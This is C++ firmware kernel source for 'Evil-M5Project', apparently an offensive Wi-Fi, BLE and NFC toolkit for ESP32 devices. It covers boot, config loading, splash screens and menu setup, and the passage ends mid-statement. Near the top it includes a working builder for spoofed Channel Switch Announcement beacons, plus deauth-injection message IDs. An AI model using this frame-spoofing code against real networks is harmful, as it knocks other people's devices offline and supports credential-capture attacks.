#include "kernel.h"
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_sleep.h>
#include <esp_heap_caps.h>
#include <esp_system.h>
#include "sd_card.h"
#include <esp_netif.h>
#include <lwip/etharp.h>
#include <lwip/ip_addr.h>
#include "ui.h"
#include "catmenu.h"
#include "storage.h"
#include "radio.h"
#include "netstore.h"
#include "theme.h"
#include "dothething.h"
#include "../registry.h"
#include "module_help.h"   // per-module 'I' help notes (flash, 0 RAM)
#include "c6_update.h"      // Tab5/CoreP4X: first-boot ESP32-C6 slave auto-flash
// Headless serial consoles reuse the real module code paths:
//   - SMB : smb2v::Smb2 client + smb2v::smbEnumShares (fully autonomous raw TCP).
//   - drone: drone_detail:: ODID parser + WiFi promiscuous / BLE scan helpers.
// (CSA has no exposed helper - build_csa_beacon/csa_stamp are private to the
//  module - so its serial path is a byte-exact standalone below.)
#include "../modules/net/smb_explorer.h"
#include "../modules/wifi/drone_detect.h"
#include "../modules/responder/ntlm_crack.h"   // ntlm_detail crypto for the `ntlmbench` serial diag

#if defined(BOARD_TAB5)
// ESP-Hosted co-processor (C6) OTA, exported by the Arduino esp-hosted lib. Lets the P4 push
// a new C6 slave image over the live SDIO link (dual OTA slots; link comes up before the
// slave's app code, so a bad image is recoverable by re-flashing). Used by the `c6flash` cmd.
extern "C" {
  esp_err_t rpc_ota_begin(void);
  esp_err_t rpc_ota_write(uint8_t* ota_data, uint32_t ota_data_len);
  esp_err_t rpc_ota_end(void);
  esp_err_t rpc_ota_activate(void);
  // Custom-data channel to the custom C6 slave (evil_engine). msg IDs 0x45xx.
  esp_err_t esp_hosted_send_custom_data(uint32_t msg_id, const uint8_t* data, size_t len);
  esp_err_t esp_hosted_register_custom_callback(uint32_t msg_id,
      void (*cb)(uint32_t id, const uint8_t* data, size_t len, void* ctx), void* ctx);
}
// C6 evil_engine message IDs
static const uint32_t C6_MSG_PROMISC  = 0x4504;  // P4->C6 {enable(1), channel(1)}
static const uint32_t C6_MSG_RXFRAME  = 0x4520;  // C6->P4 {type,rssi,ch,len_lo,len_hi, frame...}
static volatile uint32_t s_c6_rxframes = 0, s_c6_rxbytes = 0;
static void c6_rxframe_probe(uint32_t id, const uint8_t* d, size_t n, void* ctx) {
  (void)id; (void)d; (void)ctx; s_c6_rxframes++; s_c6_rxbytes += (uint32_t)n;
}
// C6 raw-TX verification via the beacon engine (msg 0x450A start / 0x452A result).
static const uint32_t C6_MSG_BEACON     = 0x450A;  // P4->C6 {ch, ssid_len, ssid...}; ssid_len=0 = stop
static const uint32_t C6_MSG_BEACON_RES = 0x452A;  // C6->P4 {running, ch, sent_lo, sent_hi, last_err}
static volatile uint32_t s_c6_beacon_sent = 0; static volatile int s_c6_beacon_err = 0, s_c6_beacon_run = 0;
static void c6_beacon_res(uint32_t id, const uint8_t* d, size_t n, void* ctx) {
  (void)id; (void)ctx;
  if (n >= 5) { s_c6_beacon_run = d[0]; s_c6_beacon_sent = (uint32_t)d[2] | ((uint32_t)d[3] << 8); s_c6_beacon_err = (int8_t)d[4]; }
}
// C6 deauth (STA raw TX) verification: msg 0x4501 inject, 0x4502 result {ch,1,count16,sent32,0,err32}.
static const uint32_t C6_MSG_DEAUTH = 0x4501, C6_MSG_RESULT = 0x4502;
// C6 BLE scan verification: msg 0x4601 start {1,active,itvl16,win16}, 0x4620 ADVRPT per device.
static const uint32_t C6_MSG_BLESCAN = 0x4601, C6_MSG_BLEADV = 0x4620;
static volatile uint32_t s_c6_blecnt = 0; static volatile int8_t s_c6_blerssi = 0;
static void c6_bleadv_probe(uint32_t id, const uint8_t* d, size_t n, void* ctx) {
  (void)id; (void)ctx; s_c6_blecnt++; if (n >= 8) s_c6_blerssi = (int8_t)d[7];
}
static volatile uint32_t s_c6_dsent = 0; static volatile int s_c6_derr = 0; static volatile bool s_c6_dgot = false;
static void c6_deauth_res(uint32_t id, const uint8_t* d, size_t n, void* ctx) {
  (void)id; (void)ctx;
  if (n >= 8)  s_c6_dsent = (uint32_t)d[4] | ((uint32_t)d[5] << 8) | ((uint32_t)d[6] << 16) | ((uint32_t)d[7] << 24);
  if (n >= 16) s_c6_derr  = (int)((uint32_t)d[12] | ((uint32_t)d[13] << 8) | ((uint32_t)d[14] << 16) | ((uint32_t)d[15] << 24));
  s_c6_dgot = true;
}
#endif

namespace evil {

// ---- CSA serial standalone (byte-exact copy of V1 src/wifi_csa.h, whose
// build_csa_beacon/csa_stamp live private inside CsaAttackModule and cannot be
// reused from here). Builds a spoofed beacon carrying a Channel Switch
// Announcement IE and transmits it for ~5s. -----------------------------------
static int kCsaBuildBeacon(uint8_t* buf, const uint8_t* bssid, const char* ssid,
                           uint8_t realch, uint8_t newch) {
  int n = 0;
  buf[n++] = 0x80; buf[n++] = 0x00;
  buf[n++] = 0x00; buf[n++] = 0x00;
  for (int i = 0; i < 6; i++) buf[n++] = 0xFF;
  memcpy(buf + n, bssid, 6); n += 6;
  memcpy(buf + n, bssid, 6); n += 6;
  buf[n++] = 0x00; buf[n++] = 0x00;
  for (int i = 0; i < 8; i++) buf[n++] = 0x00;
  buf[n++] = 0x64; buf[n++] = 0x00;
  buf[n++] = 0x01; buf[n++] = 0x04;
  uint8_t sl = (uint8_t)strlen(ssid); if (sl > 32) sl = 32;
  buf[n++] = 0x00; buf[n++] = sl; memcpy(buf + n, ssid, sl); n += sl;
  buf[n++] = 0x01; buf[n++] = 0x08;
  buf[n++] = 0x82; buf[n++] = 0x84; buf[n++] = 0x8b; buf[n++] = 0x96;
  buf[n++] = 0x24; buf[n++] = 0x30; buf[n++] = 0x48; buf[n++] = 0x6c;
  buf[n++] = 0x03; buf[n++] = 0x01; buf[n++] = realch;
  buf[n++] = 0x25; buf[n++] = 0x03; buf[n++] = 0x01; buf[n++] = newch; buf[n++] = 0x01;
  return n;
}
static void kCsaStamp(uint8_t* buf) {
  static uint16_t seq = 0;
  static uint64_t tsf = 0x0000010000000000ULL;
  uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
  buf[22] = sc & 0xFF; buf[23] = (sc >> 8) & 0xFF;
  tsf += 0x19000;
  for (int i = 0; i < 8; i++) buf[24 + i] = (uint8_t)(tsf >> (8 * i));
}

Kernel kernel;

static IMenu*         s_menu = nullptr;       // flat Menu (V1) or CatMenu (V2.0), per config
static ModuleFactory* s_factory = nullptr;   // lazy factories (one module alive at a time)
static int            s_count = 0;      // VISIBLE menu items (menu renderers + nav use this)
static int            s_countAll = 0;   // visible + menu-hidden runnable modules (name-launch/runModule reach these)
static const char* s_labels[256];   // menu label cache; raise with the module count
static uint8_t     s_itemcat[256];  // category of each visible menu item (for CatMenu)
static uint32_t    s_caps[256];     // cached caps()  (read once, no live instance)
static uint16_t    s_budget[256];   // cached heapBudgetK()
static int         s_slot[256];     // menu index -> registry factory index (menu is filtered by caps)
static uint32_t    s_gateCaps = 0;  // board caps + CAP_SD when any filesystem (SD or LittleFS) is up

// Inter-module launch (V1 runByName). kernelRequestModule() records a pending
// chain target + argument; runModule() runs it when the current module returns.
static int    s_chainReq = -1;
static String s_chainArg;
static String s_launchArg;   // argument visible to the module currently running
static bool   s_jsonOut = false;   // V1 g_jsonOut: structured JSON output for query commands

void nfcSerialConsole(const String& args);    // headless mini-PM3 HF console (defined in cap_nfc.h, registry TU)
void st25SerialConsole(const String& args);   // headless ST25TB console (read/save/write/restore)
void chameleonSerialConsole(const String& args);   // ChameleonUltra BLE console (connect/scan/...)
void calypsoSerialConsole(const String& args);      // headless Calypso/ISO-14443-B layer-4 probe (V1 nfcb)
bool irSerialConsole(const String& line);           // headless IR TX verbs (nec/necext/samsung/sirc/rc5/raw/file/power/dazzle)
void relaySerialConsole(const String& args);         // headless NFC relay/emul console (relayb/vcard/relaystop/relaylog)
int  nfcReadTagCode(char* out, int outLen);          // TagTinker bridge: one-shot NFC read (-1 no HAT / 0 no tag / 1 ok), defined in cap_nfc.h
void wardrivingStatPrint();                          // V1 'wdstat' live counters (global mirror)
#ifdef EVIL_LITE
// On the reduced 4MB build the NFC/Chameleon modules are compiled out, so their serial-console
// handlers have no definition. Stub them so pollSerial() still links; those commands no-op.
void nfcSerialConsole(const String&) {}
void st25SerialConsole(const String&) {}
void chameleonSerialConsole(const String&) {}
void calypsoSerialConsole(const String&) {}
void relaySerialConsole(const String&) {}
int  nfcReadTagCode(char*, int) { return -1; }   // no HAT on the reduced build
#endif

void kernelRequestModule(const char* name, const char* arg) {
  if (!name) return;
  for (int i = 0; i < s_countAll; ++i) {   // s_countAll: also reaches menu-hidden modules (Download /evil)
    if (s_labels[i] && strcmp(s_labels[i], name) == 0) {
      s_chainReq = i;
      s_chainArg = arg ? arg : "";
      return;
    }
  }
}
const char* kernelLaunchArg() { return s_launchArg.c_str(); }

// Visible-menu introspection for Settings' "Auto at boot" picker (index == casetostartatboot).
const char* kernelMenuLabel(int index) { return (index >= 0 && index < s_count) ? s_labels[index] : nullptr; }
int         kernelMenuCount() { return s_count; }

// Background service (V1 global captive portal). Registered by the portal module; the
// Kernel pumps it every frame of the menu and of any running module.
static void (*s_bgPump)()   = nullptr;
static bool (*s_bgActive)() = nullptr;
void kernelSetBackgroundService(void (*pump)(), bool (*active)()) { s_bgPump = pump; s_bgActive = active; }
bool kernelBackgroundActive() { return s_bgActive ? s_bgActive() : false; }
void kernelPumpBackground() { if (s_bgPump && s_bgActive && s_bgActive()) s_bgPump(); }

// V1 setup() boot messages (random hacker-style splash line). A representative
// selection of the V1 startUpMessages[] set.
static const char* const kBootMsgs[] = {
  "  There is no spoon...", "    Hack the Planet!", " Accessing Mainframe...",
  "    Cracking Codes...", "Decrypting Messages...", "Infiltrating the Network.",
  " Bypassing Firewalls...", "Exploring the Deep Web...", "Launching Cyber Attack...",
  " Running Stealth Mode...", "   Gathering Intel...", " Breaking Encryption...",
  "Anonymous Mode Activated.", "Initiating Protocol 47...", "  Running the Matrix...",
  "   Uploading Virus...", "Downloading Internet...", "  Root Access Granted.",
  "Cyberpunk Mode: Engaged.", "  Zero Days Exploited.", " Firewall: Deactivated.",
  "  Accessing StarkNet...", "   Activating Skynet...", "   Booting HAL 9000...",
  "   Hacking the Gibson...", "  Accessing SHIELD DB...", "           42           ",
  "    Don't be a Skidz !", "  Hack,Eat,Sleep,Repeat", " For educational purpose",
  "   HACK THE PLANET !!!", "   You know FlipperZero?", "   You know Pwnagotchi ?",
  " Show me what you got !!!", " Do you have good Karma ?", "       Pickle Rick !!!",
  "   Szechuan Sauce Quest.", "     Meeseeks Mayhem.", "   Schwifty Shenanigans.",
  "  Dimension C-137 Chaos.", "Wubba Lubba Dub Dub!", "  Reviving Lost Codes...",
  "Conjuring Cyber Spells...", " Sneaking into Mordor...", "Manipulating the Force...",
  "Decrypting the Enigma...", "  Navigating the Grid...", " Surfing the Dark Web...",
  " Scanning the Horizon...", "  Escaping the Matrix...",
};

// V1 (ino:2055) SD-mandatory screen: red-bordered Navy box, GREEN "SD Card Error" (size 2)
// + RED subtitle (size 1) on the theme bg. Drawn without delay so it is also screenshot-able
// via the `splash_nosd` debug command.
static void drawSdErrorScreen(Display& d) {
  int W = d.width(), H = d.height();
  // Distinguish an empty slot from a card we cannot read (wrong format - exFAT/NTFS - or
  // corrupt), so the hint is actionable instead of a bare "no SD". storage() set the status
  // from a low-level CMD0 probe when the mount failed.
  const bool unreadable = storage().sdStatus() == Storage::SdStatus::Unreadable;
  const char* line1 = unreadable ? "SD card unreadable" : "No SD card";
  const char* line2 = unreadable ? "Format it as FAT32" : "Insert a FAT32 microSD";
  const char* line3 = "exFAT/NTFS not supported";
  d.fillRect(0, 0, W, H, theme().menuBg);                 // V1 menuBackgroundColor
  d.drawRect(10, 20, W - 20, H - 40, color::Red);         // V1 red border
  d.fillRect(11, 21, W - 22, H - 42, theme().taskbarBg);  // V1 taskbarBackgroundColor inner fill
  // Draw one centred line, shrinking the font from `want` until it fits the box width, so
  // nothing spills off the left on a narrow 128px panel (AWOK Mini) yet stays big on 240px+.
  const int avail = W - 24;
  auto line = [&](const char* s, Color fg, float want, int y) {
    d.setText(fg, theme().taskbarBg, 1.0f);
    int w1 = d.textWidth(s); if (w1 < 1) w1 = 1;
    float sz = want;
    if ((float)avail / w1 < sz) sz = (float)avail / w1;
    if (sz < 0.6f) sz = 0.6f;
    d.setText(fg, theme().taskbarBg, sz);
    d.text((W - d.textWidth(s)) / 2, y, s);
  };
  line("SD Card Error", color::Green, 2.0f, H * 20 / 100);   // V1 TFT_GREEN, size 2
  line(line1, color::Red, 1.0f, H * 43 / 100);               // V1 TFT_RED, size 1
  line(line2, color::Red, 1.0f, H * 58 / 100);
  line(line3, color::Red, 1.0f, H * 73 / 100);               // clears the bottom border
  d.flush();
}

static void bootSplash(Display& d, bool sdOk) {
  auto center = [&](const char* s, int y) { d.text((d.width() - d.textWidth(s)) / 2, y, s); };

  // V1: SD is mandatory on boards that HAVE an SD slot (Cardputer/Core2/CYD...) -> show the
  // error if the card is missing. SD-less boards (sticks, no CAP_SD) run on internal LittleFS
  // instead, so they must NOT show "SD Card Error" (storage() already mounted LittleFS).
  if (!sdOk && (board().caps & CAP_SD)) { drawSdErrorScreen(d); delay(4000); }

  // V1.5.9 (ino:2090): low-battery warning at boot, AFTER SD is up (image loads from SD) and
  // BEFORE the startup image. Threshold 15%. boardBattery() returns -1 on boards without a
  // battery gauge (e.g. CYD) -> the warning is simply skipped there. Fallback to a drawn
  // message if /evil/img/low-battery-cardputer.jpg is absent.
  if (sdOk) {
    int batt = boardBattery();
    if (batt >= 0 && batt < 15) {
      Serial.println(F("------------------- !!!! Low Battery !!!! -------------------"));
      if (!boardBootImage("/evil/img/low-battery-cardputer.jpg")) {
        d.clear(color::Black);
        d.setText(color::Red, color::Black, 1.5f);
        center("Low Battery", 45);
        d.setText(color::White, color::Black, 1.0f);
        char b[40]; snprintf(b, sizeof b, "%d%% - please charge", batt);
        center(b, 85);
        d.flush();
      }
      delay(1000);
    }
  }

  // Startup image/sound from the SD config (Set Startup Image/Sound in Settings),
  // with the V1 defaults. If the image is shown, give it a beat then play.
  String imgPath = storage().cfgStr("startupImage", "/evil/img/startup.jpg");   // single universal splash, CONTAIN-scaled per panel
  String sndPath = storage().cfgStr("startupSound", "/evil/audio/sample.mp3");
  bool snd = storage().cfgInt("soundOn", 0) != 0;   // V1 default: sound OFF when key absent
  // V1 randomOn (getRandomImage/getRandomSound): pick a random file from the SD folders
  // instead of the fixed startup image/sound. The toggle existed but was inert in V2.
  if (storage().cfgInt("randomOn", 0)) {
    auto pick = [](const char* dir, const char* ext, const String& fb) -> String {
      File d = SD.open(dir); if (!d) return fb;
      int cnt = 0; for (File f = d.openNextFile(); f; f = d.openNextFile()) { String nl = f.name(); nl.toLowerCase(); if (nl.endsWith(ext)) cnt++; f.close(); }
      d.close(); if (cnt == 0) return fb;
      int target = (int)(esp_random() % (uint32_t)cnt), i = 0; String chosen = fb;
      d = SD.open(dir); if (!d) return fb;
      for (File f = d.openNextFile(); f; f = d.openNextFile()) { String n = f.name(); String nl = n; nl.toLowerCase();
        if (nl.endsWith(ext)) { if (i++ == target) { int sl = n.lastIndexOf('/'); if (sl >= 0) n = n.substring(sl + 1); chosen = String(dir) + "/" + n; f.close(); break; } } f.close(); }
      d.close(); return chosen;
    };
    imgPath = pick("/evil/img", ".jpg", imgPath);
    sndPath = pick("/evil/audio", ".mp3", sndPath);
  }
  bool img = boardBootImage(imgPath.c_str());
  Serial.printf("[SPLASH] img '%s' sd=%d -> %s\n", imgPath.c_str(), storage().sdOk() ? 1 : 0, img ? "SHOWN" : "no-file");
  if (img) { if (snd) boardPlayMp3(sndPath.c_str()); delay(1500); }

  // Title screen: two dividers + name/author/version, laid out like V1 setup().
  // The V1 layout (size 1.5, Y=30/112) is tuned for the 135px Cardputer. On a big panel
  // (Tab5, 720px) that leaves the splash tiny in the top corner, so scale the font + Y by
  // the panel height. ss==1.0 on every other board -> the literal coords are byte-identical.
  d.clear(color::Black);
#if defined(BOARD_COREP4X)
  float ss = (float)d.height() / 135.0f; if (ss < 1.0f) ss = 1.0f; if (ss > 1.3f) ss = 1.3f;
#elif defined(BOARD_TAB5)
  float ss = (float)d.height() / 135.0f; if (ss < 1.0f) ss = 1.0f; if (ss > 4.5f) ss = 4.5f;
#elif defined(EVIL_SMALL_UI)
  const float ss = 0.7f;   // AWOK Mini 128x128: the 135px-tuned splash (size 1.5) overflows -> shrink to fit
#else
  const float ss = 1.0f;
#endif
  const int textY = (int)(30 * ss), off = (int)(10 * ss);
  d.drawLine(0, textY - off, d.width(), textY - off, color::White);
  d.drawLine(0, textY + off + (int)(30 * ss), d.width(), textY + off + (int)(30 * ss), color::White);
  d.setText(color::White, color::Black, 1.5f * ss);
  center("Evil-M5Project", textY);   // device-agnostic title (was "Evil-Cardputer"); V2 runs on many boards
  center("By 7h30th3r0n3", textY + (int)(20 * ss));
  center("v2.0.0 2026",   textY + (int)(45 * ss));

  randomSeed(esp_random());
  String msgS = kBootMsgs[random(sizeof(kBootMsgs) / sizeof(kBootMsgs[0]))];
  msgS.trim();   // strip the V1 leading/trailing spaces: counted by textWidth they shove the centered text off to the side (worse at 1.5)
  const char* msg = msgS.c_str();
  d.setText(color::Green, color::Black, 1.5f * ss);   // V1 draws it at the title size (1.5)
  // Random boot line, centred, split onto two centred lines when it is too wide (V1 wraps it).
  if (d.textWidth(msg) <= d.width() - 10) {
    center(msg, (int)(112 * ss));
  } else {
    String m(msg);
    int mid = (int)m.length() / 2, sp = -1;
    for (int i = mid; i > 0; --i)              if (m[(unsigned)i] == ' ') { sp = i; break; }
    if (sp < 0) for (int i = mid; i < (int)m.length(); ++i) if (m[(unsigned)i] == ' ') { sp = i; break; }
    if (sp < 0) { center(msg, (int)(112 * ss)); }
    else { center(m.substring(0, sp).c_str(), (int)(106 * ss)); center(m.substring(sp + 1).c_str(), (int)(120 * ss)); }
  }
  d.flush();

  if (!img && snd) boardPlayMp3(sndPath.c_str());
  delay(150);    // brief beat; the WiFi scan/connect that follows keeps the splash text up
}

// The boot WiFi scan + auto-connect, done EARLY (right after storage, before config/
// theme/splash) and kept RESIDENT like V1. Initializing the WiFi stack on the
// emptiest heap keeps its many small allocations at the bottom so the rest of the
// heap stays contiguous; doing it late (after config/theme/image) and then
// esp_wifi_deinit()-ing scattered the heap to a ~30K largest block despite ~90K free.
static void bootWifiScanConnect(Display& d) {
  WiFi.mode(WIFI_STA);
  int found = WiFi.scanNetworks();
  netStore().populateFromScan(found);
  WiFi.scanDelete();
  String ss = storage().cfgStr("wifi_ssid", "");
  if (ss.length()) {   // V1 auto-connect at boot
    String pw = storage().cfgStr("wifi_pass", "");
    WiFi.begin(ss.c_str(), pw.c_str());
    for (int i = 0; i < 16 && WiFi.status() != WL_CONNECTED; ++i) delay(500);  // up to 8s
    if (WiFi.status() == WL_CONNECTED) {
      // Overlay a connect line at the bottom WITHOUT clearing: the startup splash
      // (image/title/message) stays on screen the whole time the scan+connect runs.
      int y = d.height() - 14;
      d.fillRect(0, y, d.width(), 14, color::Black);
      d.setText(color::Green, color::Black, 1.0f);
      char cl[48]; snprintf(cl, sizeof cl, "Connected: %s", ss.c_str());
      d.text((d.width() - d.textWidth(cl)) / 2, y + 2, cl);
      d.flush(); delay(600);
    }
  }
  // WiFi stays up (V1 behavior); the arbiter powers it down only when a BLE module
  // needs the heap. This keeps the menu's largest free block high.
}

// Restore config at boot from the SD file (V1 restoreConfigParameter): V1 keeps
// every setting in /evil/config/config.txt as key=value lines. Load them all into
// the V2 config store so the modules read the SD-persisted values (wifi/ssh/llm/
// portal/theme/probes/...), then apply the hardware-affecting ones.
static void loadConfigFromSD() {
  String cfg;
  if (storage().sdOk() && storage().readText("/evil/config/config.txt", cfg)) {
    int start = 0, n = (int)cfg.length();
    while (start < n) {
      int nl = cfg.indexOf('\n', start);
      if (nl < 0) nl = n;
      String line = cfg.substring(start, nl);
      start = nl + 1;
      line.trim();
      int eq = line.indexOf('=');
      if (eq <= 0 || line.startsWith("#")) continue;
      String key = line.substring(0, eq); key.trim();
      String val = line.substring(eq + 1);           // keep the value as-is (may be empty)
      storage().cfgLoad(key.c_str(), val);            // RAM only: this IS the file, do not rewrite it
    }
  }
  // Hardware-affecting settings. V1 brightness/volume are 0-255.
  // V1 applied brightness (default 89 = 35% of 255) and volume (default 180) at boot even
  // when the key is absent. Stored 0-255; boardSetBrightness wants 0-100, so always *100/255.
  int br = storage().cfgInt("brightness", 89);
  boardSetBrightness((br < 0 ? 89 : br) * 100 / 255);
  int cf = storage().cfgInt("cpu_freq", 0);
#if defined(BOARD_TAB5)
  // ESP32-P4: valid CPU freqs are 360/400 MHz (400 only on silicon rev >=3.0; older revs fall
  // back to 360). Never apply the <=240 Cardputer cap here (that would throttle the P4).
  if (cf >= 360) { if (!setCpuFrequencyMhz(cf)) setCpuFrequencyMhz(360); }
#else
  if (cf >= 80 && cf <= 240) setCpuFrequencyMhz(cf);
#endif
  int vol = storage().cfgInt("volume", 180);
  if (vol >= 0 && vol <= 255) boardSetVolume(vol);
  // V1 config uses "wifi_password"; the V2 Connect/modules read "wifi_pass". Alias
  // it so the saved network is usable (same for the startup image/sound paths).
  String wp = storage().cfgStr("wifi_password", "");
  if (wp.length() && storage().cfgStr("wifi_pass", "").length() == 0)
    storage().cfgLoad("wifi_pass", wp);   // boot alias, RAM only (don't rewrite the file)
  // Portal AP identity is separate from the STA creds. V1 SD config stored the
  // portal SSID as "cloned_ssid" and the portal password as "portal_password";
  // the V2 portal modules read "portal_ssid"/"portal_pass". Alias them at boot
  // (RAM only) so a V1 config.txt still drives the portal without leaking wifi_ssid.
  String cs = storage().cfgStr("cloned_ssid", "");
  if (cs.length() && storage().cfgStr("portal_ssid", "").length() == 0)
    storage().cfgLoad("portal_ssid", cs);   // boot alias, RAM only
  String pp = storage().cfgStr("portal_password", "");
  if (pp.length() && storage().cfgStr("portal_pass", "").length() == 0)
    storage().cfgLoad("portal_pass", pp);   // boot alias, RAM only
  // V1 used camelCase LLM keys; the V2 LLM module reads snake_case. Alias a V1 SD
  // config so LLM Chat Stream works without editing config.txt by hand.
  struct Alias { const char* v1; const char* v2; };
  static const Alias kAliases[] = {
    {"llmHost", "llm_host"}, {"llmhttpsPort", "llm_port"}, {"llmapiPath", "llm_api_path"},
    {"llmModel", "llm_model"}, {"llmMaxTokens", "llm_max_tokens"},
    {"llmUser", "llm_user"}, {"llmPass", "llm_pass"},
  };
  for (const auto& a : kAliases) {
    String v = storage().cfgStr(a.v1, "");
    if (v.length() && storage().cfgStr(a.v2, "").length() == 0) storage().cfgLoad(a.v2, v);
  }
}

static Nav pollSerial(int& runReq);   // fwd decl (defined below) for the boot auto-launch

// Crash breadcrumb: survives a panic/WDT reset (RTC no-init RAM, not cleared on reboot).
// Set just before a module's enter(), cleared after exit(), reported at the next boot.
// Lets us see WHICH module killed the board even when its panic text never reached the
// PC (USB-gadget modules detach the USB-JTAG serial before they die).
static RTC_NOINIT_ATTR uint32_t s_bcMagic;
static RTC_NOINIT_ATTR uint32_t s_bcHeap;
static RTC_NOINIT_ATTR char     s_bcName[32];
static const uint32_t kBcLive = 0xB00CA11Eu;
static const char* resetName(esp_reset_reason_t r) {
  switch (r) {
    case ESP_RST_POWERON: return "POWERON"; case ESP_RST_SW: return "SW";
    case ESP_RST_PANIC: return "PANIC";     case ESP_RST_INT_WDT: return "INT_WDT";
    case ESP_RST_TASK_WDT: return "TASK_WDT"; case ESP_RST_WDT: return "WDT";
    case ESP_RST_BROWNOUT: return "BROWNOUT"; case ESP_RST_DEEPSLEEP: return "DEEPSLEEP";
    case ESP_RST_EXT: return "EXT";         case ESP_RST_SDIO: return "SDIO";
    default: return "OTHER";
  }
}
static void bootReportCrumb() {
  esp_reset_reason_t r = esp_reset_reason();
  if (s_bcMagic == kBcLive) {
    s_bcName[sizeof(s_bcName) - 1] = 0;
    Serial.printf("[BOOT] reset=%s (%d) WHILE module '%s' was running (heap at enter %uK)\n",
                  resetName(r), (int)r, s_bcName, (unsigned)(s_bcHeap / 1024));
  } else {
    Serial.printf("[BOOT] reset=%s (%d)\n", resetName(r), (int)r);
  }
  s_bcMagic = 0;
}

void Kernel::begin() {
  boardBegin();
  bootReportCrumb();
  bool sd = storage().begin();   // SD + NVS; modules use this for files/config
  loadConfigFromSD();            // mirror /evil/config/config.txt into config + apply HW
#if defined(BOARD_TAB5)
#if defined(BOARD_COREP4X)
  boardSetRotation(storage().cfgInt("screen_rotation", 0));
#else
  boardSetRotation(storage().cfgInt("screen_rotation", 3));
#endif
#endif
  { String tp = storage().cfgStr("selectedTheme", "/evil/theme.ini"); loadTheme(tp.c_str()); }  // V1 restoreThemeParameters
  // V1 setup() order: draw the startup IMAGE + title/message FIRST, while the heap is
  // still full so the ~200K JPG buffer can allocate, THEN run the WiFi scan + auto-connect
  // WHILE the splash text stays on screen. (Scanning first left the WiFi stack resident, so
  // boardBootImage could not malloc the JPG -> blank startup, and the scan was a separate
  // black-screen wait instead of happening under the splash text as in V1.)
  bootSplash(*board().display, sd);        // image + title + random line + sound (full heap)
  bootWifiScanConnect(*board().display);   // V1: scan + auto-connect during the splash text.
#if defined(BOARD_TAB5)
  evil::c6MaybeUpdate(*board().display);   // Tab5/CoreP4X: flash the embedded evil C6 slave on first boot
#endif
  // V1 behaviour: a network joined at boot STAYS joined (taskbar C:On, modules use it directly).
  // Only when boot did NOT connect (no saved creds / AP absent) do we reclaim the ~30K WiFi stack
  // for the menu. Keeping it costs menu heap (~90K -> ~59K) but the screen no longer needs a 31K
  // contiguous canvas (banded renderer), and the arbiter still drops WiFi for BLE modules.
  // (Measured 2026-11-28: the ~30K largest-free-block ceiling is intrinsic to the IDF 3.3.10
  // stack either way, so tearing down never bought a full-screen canvas.)
  if (WiFi.status() != WL_CONNECTED) {
#if defined(BOARD_TAB5)
    // Tab5 (C6 over ESP-Hosted SDIO): esp_wifi_deinit() destroys the SDIO DMA mempool
    // (created now, while internal RAM is free). A later module re-init fails to recreate
    // it on fragmented RAM -> sdio_mempool_create crash. Keep the stack RESIDENT so the
    // mempool lives for the whole session; the ~30K is trivial against 32 MB PSRAM.
    WiFi.disconnect(false, false);
    radio().setLinkWanted(true);
#else
    WiFi.disconnect(true, true);
    WiFi.mode(WIFI_OFF);
    esp_wifi_deinit();
#endif
  } else {
    radio().setLinkWanted(true);   // joined at boot: keep/restore it across modules (V1)
  }
  // Registry metadata scan AFTER WiFi init: some module constructors enqueue onto a
  // FreeRTOS queue that WiFi init creates, so scanning before WiFi asserts xQueueGenericSend
  // (queue.c:936) and boot-loops. Build + read metadata + free each one in turn - only one
  // transient instance at a time, so the menu runs with zero modules resident. name()
  // returns a string literal, so the cached pointer stays valid after delete.
  // Effective capability mask for gating/filtering: the board's hardware caps, plus CAP_SD when
  // ANY filesystem is mounted (real SD, or the internal-flash LittleFS used SD-less on sticks) so
  // storage-dependent modules run on SD-less boards via LittleFS instead of being needlessly hidden.
  s_gateCaps = board().caps | (storage().fsReady() ? (uint32_t)CAP_SD : 0u);
  int rawCount = 0;
  s_factory = registryFactories(rawCount);
  if (rawCount > 256) rawCount = 256;
  // Build the menu from ONLY the modules this board can actually run: a module whose required caps
  // (e.g. CAP_HAT_BUS for Sub-GHz/NFC/LoRa, CAP_USB_HOST for BadUSB) aren't met would just hit the
  // "N/A capability missing" screen, so we never list it (user: don't show what can't work here).
  // s_slot[] maps the compacted menu index back to the real registry factory index.
  int catCnt = 0; uint8_t* cats = registryCategories(catCnt);
  int n = 0;
  for (int i = 0; i < rawCount && n < 256; ++i) {
    Module* m = s_factory[i]();
    if (!m) continue;
    uint32_t c = m->caps(); const char* nm = m->name(); uint16_t b = m->heapBudgetK(); bool hid = m->menuHidden();
    delete m;
    if ((c & ~s_gateCaps) != 0) continue;   // board can't run it -> hide from the menu
    if (hid) continue;                      // runnable but not listed; appended in the second pass below
    s_labels[n] = nm; s_caps[n] = c; s_budget[n] = b; s_slot[n] = i;
    s_itemcat[n] = (i < catCnt) ? cats[i] : (uint8_t)CAT_SYS;
    ++n;
  }
  s_count = n;   // VISIBLE items only: CatMenu/Menu and all nav bounds use s_count
  // Second pass: menu-hidden-but-runnable modules (e.g. "Download /evil Files", reachable only from
  // Settings). Appended AFTER s_count so the menu never shows them, while kernelRequestModule() and
  // runModule() still reach them by index. s_countAll spans visible + hidden.
  for (int i = 0; i < rawCount && n < 256; ++i) {
    Module* m = s_factory[i]();
    if (!m) continue;
    uint32_t c = m->caps(); const char* nm = m->name(); uint16_t b = m->heapBudgetK(); bool hid = m->menuHidden();
    delete m;
    if ((c & ~s_gateCaps) != 0 || !hid) continue;
    s_labels[n] = nm; s_caps[n] = c; s_budget[n] = b; s_slot[n] = i;
    s_itemcat[n] = (i < catCnt) ? cats[i] : (uint8_t)CAT_SYS;
    ++n;
  }
  s_countAll = n;
  // V2.0 toggle: categorized card menu vs the flat V1 list. Rebuilt live by Settings.
  // Default ON: categorized is the V2 default; flat is opt-in via Settings.
  if (storage().cfgInt("menu_categorized", 1))
    s_menu = new CatMenu(*board().display, s_labels, s_itemcat, s_count);
  else
    s_menu = new Menu(*board().display, "Evil V2", s_labels, s_count);
#if defined(BOARD_GENERIC)
  // Let the `shot` command screenshot a direct-mode (unreadable) touch panel by re-rendering the menu
  // into an off-screen capture canvas. Uses the live global s_menu, so it tracks menu rebuilds.
  boardSetShotRedraw([]() { if (s_menu) s_menu->draw(); });
#endif
  board().display->setAutoBuffer(true);   // flicker-free menu (V1-style off-screen canvas)
  board().display->setTransientBuffer(true);   // ...held only while a frame is drawn
  s_menu->draw();
  Serial.printf("[V2] boot ok board=%s heap=%uK modules=%d sd=%d\n",
